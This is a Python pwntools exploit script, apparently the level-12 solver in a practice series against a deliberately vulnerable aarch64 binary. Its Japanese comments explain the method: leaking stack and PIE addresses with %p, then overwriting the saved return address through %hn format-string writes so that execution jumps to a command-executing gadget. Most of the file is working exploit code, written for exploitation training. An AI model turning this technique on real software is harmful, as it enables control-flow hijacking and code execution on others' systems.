"""書式文字列の書き込み側。%hn で戻り先を書き換える（GOT は Full RELRO で不可）（Lv12）。"""

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

def run_level12() -> bool:
    """書式文字列の「書き込み」側。%hn で戻り先（vuln の保存 x30）を書き換える。

    リークだけの Lv5 に対して、こちらは書く段階。Full RELRO なので GOT は狙えず、
    スタック上の戻り先を直接壊すことになる。

      1) %42$p（x29）と %43$p（戻り先）でスタックと PIE を得る。buf = x29 - 280
      2) buf+64 以降に「書き込み先アドレス」を並べる（arg 17,18,19 になる）
      3) %<値>c%17$hn ... で戻り先（buf+272）の下位 3 ハーフワードを gadget_exec_cmd に
    """
    elf = ELF("./hello_aarch64_fmt", checksec=False)

    for attempt in range(1, 31):
        io = process("./hello_aarch64_fmt")
        io.sendline(b"%42$p.%43$p")
        line = io.recvline(timeout=3).decode(errors="replace").strip()
        try:
            x29, ret = (int(v, 16) for v in line.split("."))
        except ValueError:
            io.close()
            continue
        buf = x29 - 280
        pie = pie_from_ret(elf, ret)
        if pie & 0xFFF or pie == 0:
            io.close()
            continue

        tgt = pie + elf.symbols["gadget_exec_cmd_lv12"]
        # 上位 2 バイトは 0x0000 のままなので 3 ハーフだけ書く。ポインタは buf+64 に並べる。
        payload = fmtpayload.build_payload(
            tgt, [buf + 272 + 2 * i for i in range(3)],
            first_index=17, ptr_offset=64, terminate=True)
        if len(payload) > 256 or not clean(payload):
            io.close()
            continue

        log.success(f"buf={buf:#x} pie={pie:#x} tgt={tgt:#x} (attempt {attempt}, payload={len(payload)}B)")
        io.sendline(payload)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-150:])
        return stage_marker(12) in out
    return False


def run() -> bool:
    return run_level12()
